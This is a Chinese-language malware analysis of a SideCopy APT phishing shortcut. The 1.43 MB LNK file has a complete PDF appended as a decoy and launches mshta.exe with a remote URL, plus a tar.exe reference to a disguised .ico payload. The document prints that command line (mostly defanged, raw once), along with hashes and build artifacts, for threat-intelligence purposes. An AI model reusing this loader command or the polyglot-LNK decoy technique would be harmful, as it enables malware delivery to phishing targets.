# [sample] APT_SideCopy_PolyglotEmbeddedPDF_MshtaTarLNK_324ab6f3（南亚 SideCopy APT 1.43MB 多态内嵌真 PDF 快捷方式：尾部拼接 PDF-1.7 与 mshta/tar 联合加载链）

* **攻击类型**：APT 定向鱼叉式网络钓鱼与多态复合体快捷方式投递（1.43 MB 超大体积 LNK 尾部拼接完整 `%PDF-1.7` 文档掩护 + `mshta.exe` 联合 `tar.exe` 远程载荷加载链）
* **活跃时间与地区**：2023-11-30（MalwareBazaar 首次捕获） · 南亚地区 · 单样本实测体积 `1,434,394` 字节（约 1.43 MB，其中标准 ShellLink 头与参数区占前 `1,143` 字节，其余绝大部分为尾部拼接的 PDF 文档流）
* **涉事软件与样本**：
  * **恶意家族与投递载体**：`SideCopy-APT` / 多态复合体 Windows 快捷方式（`.lnk`，MalwareBazaar 原始交付文件名记录：`Homosexuality - Reforms pdf.lnk`）
  * **执行链与远程载荷托管 URL**：目标 `C:\Windows\System32\mshta[.]exe`；命令行参数包含 `hxxps://masterrealtors[.]in/assets/css/files/db/acr` 及 `tar[.]exe=hxxps://masterrealtors[.]in/assets/css/files/db/acrcrn/word[.]ico`
  * **构建环境残留标识**：字节片段含工作区标记 `User Location`、主机名 `desktop-g4b6mh4` 与本地安全标识符 `S-1-5-21-1839828555-1754563426-1606662802-1001`
  * **实样 SHA-256 与本地样本总库路径**：`324ab6f36d61a5a89992a267271f2b433e1cd595a54e262e04f91c0230c4be23`（原始归档包 SHA-256：`d818f3138a1cf43789e8a60215a3ac2dfd200d9dec468d2a03a84888c1d46fb1`；本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/SideCopy-APT_324ab6f36d61_324ab6f36d61a5a89992a267271f2b433e1cd595a54e262e04f91c0230c4be23.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SideCopy-APT_324ab6f36d61a5a8.lnk`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：社会议题 PDF 文档伪装投递

* **行为序列与强迫交互**：
  1. 外部情报将该样本归属为南亚 `SideCopy` APT 行动周期的鱼叉投递物，样本采用社会政策改革主题命名（MalwareBazaar 提交记录为 `Homosexuality - Reforms pdf.lnk`），伪装成可读的 PDF 报告文档投递至目标主机。
  2. 与常规 1–3 KB 的快捷方式不同，该 `.lnk` 文件体积被刻意膨胀至 `1,434,394` 字节（约 1.43 MB），在文件大小上高度贴近真实多页 PDF 报告，以此降低受害者在资源管理器查看文件属性时的戒心，并稀释部分对大体积样本实施体积截断的网关与静态提取器扫描效果。
* **真实诱骗原话 / 界面文案**：

> **【样本投递文件名（MalwareBazaar 记录，英文原文与中文直译）】**
> * `"Homosexuality - Reforms pdf.lnk"`（《同性恋——改革》PDF 快捷方式）

#### 阶段 2：多态内嵌 `%PDF-1.7` 载体双击触发

* **行为序列与强迫交互**：
  1. 受害者在 Windows 资源管理器中双击该文件时，系统仅解析文件头部前 `1,143` 字节的标准 ShellLink 结构并启动其指向的可执行目标，而不会直接用 PDF 阅读器打开文件本身。
  2. 在该 ShellLink 结构紧邻其后的字节偏移 `1143` 处，攻击者直接拼接了完整的 `%PDF-1.7` 文档对象流（含 `4 0 obj`、`/Filter /FlateDecode` 等标准 PDF 结构直至 `/Root 1 0 R /Size 62` 与 `%%EOF` 结束标志），作为内置掩护诱饵文件体。
* **真实诱骗原话 / 界面文案**：原文未披露邮件或压缩包外层的附加交互文案。

#### 阶段 3：`mshta.exe` 与 `tar.exe` 串联拉取远端载荷

* **行为序列与强迫交互**：
  1. 双击快捷方式后，系统执行 `C:\Windows\System32\mshta.exe`，并传入混合命令参数字符串 `C:\Windows\System32\>"https://masterrealtors[.]in/assets/css/files/db/acr" && tar.exe=https://masterrealtors[.]in/assets/css/files/db/acrcrn/word.ico`。
  2. 该指令链一方面通过 `mshta.exe` 访问远程被控/托管路径 `hxxps://masterrealtors[.]in/assets/css/files/db/acr` 拉取并执行远程 HTA/脚本载荷，另一方面将 `tar.exe` 参数与伪装为图标后缀的远程资源 `hxxps://masterrealtors[.]in/assets/css/files/db/acrcrn/word[.]ico` 关联，构成远端取件与解压执行型加载链（注：本地静态字节中 `word[.]ico` URL 出现于命令行参数内，未单独在 ShellLink 图标字段字节中检出）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面弹出文案。

#### 阶段 4：真诱饵展示与后续载荷落地边界

* **行为序列与强迫交互**：
  1. 结合 `SideCopy` 同家族复合 LNK 投递链，远程 HTA/脚本被拉起后通常将文件内嵌或下载的真实 PDF 文档释出并在前台打开，使受害者看到正常 PDF 内容从而掩盖后台驻留动作；同时进一步投放 `ActionRAT`、`AuTo Stealer` 或 .NET RAT 等间谍模块。
  2. 就本单包离线样本而言，远端 URL `masterrealtors[.]in` 托管的 `acr` 与 `word[.]ico` 响应载荷未落盘，静态可确证范围为 LNK 执行命令参数及尾部完整 `%PDF-1.7` 文档拼接结构。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

1. **多态复合体文件结构（提取自本地实样 `324ab6f3...lnk`，总长 `1,434,394` 字节）**：
   * **偏移 `0`–`1142`（ShellLink 结构区）**：
     * 指向目标：`C:\Windows\System32\mshta.exe`
     * UTF-16 参数字符串（已对域名做脱敏防误触处理）：
       ```text
       C:\Windows\System32\>"hxxps://masterrealtors[.]in/assets/css/files/db/acr" && tar.exe=hxxps://masterrealtors[.]in/assets/css/files/db/acrcrn/word[.]ico
       ```
     * 环境残留指纹：`User Location`、主机名 `desktop-g4b6mh4`、本地安全标识符 `S-1-5-21-1839828555-1754563426-1606662802-1001`。
   * **偏移 `1143`–`1434393`（内嵌真 PDF 文档流）**：
     ```text
     %PDF-1.7

     4 0 obj
     <<
     /Filter /FlateDecode
     /Length 21848
     >>
     stream
     ...
     trailer
     <<
     /Info 61 0 R
     /Root 1 0 R
     /Size 62
     >>
     startxref
     1431928
     %%EOF
     ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无专门针对本单样本的公开网页报告（同家族攻击脉络与关联事件参见：[SideCopy 利用虚构社交账号与防务公文快捷方式诱导双击植入 ActionRAT 远控案](./%5BAPT%5D%20SideCopy%E5%88%A9%E7%94%A8%E8%99%9A%E6%9E%84%E7%A4%BE%E4%BA%A4%E8%B4%A6%E5%8F%B7%E4%B8%8E%E9%98%B2%E5%8A%A1%E5%85%AC%E6%96%87%E5%BF%AB%E6%8D%B7%E6%96%B9%E5%BC%8F%E8%AF%B1%E5%AF%BC%E5%8F%8C%E5%87%BB%E6%A4%8D%E5%85%A5ActionRAT%E8%BF%9C%E6%8E%A7%E6%A1%88.md)）
* **真实下载样本**（来源池：MalwareBazaar）：
  * `SideCopy-APT`（`Homosexuality - Reforms pdf.lnk`）| SHA-256: `324ab6f36d61a5a89992a267271f2b433e1cd595a54e262e04f91c0230c4be23` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/SideCopy-APT_324ab6f36d61_324ab6f36d61a5a89992a267271f2b433e1cd595a54e262e04f91c0230c4be23.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SideCopy-APT_324ab6f36d61a5a8.lnk`
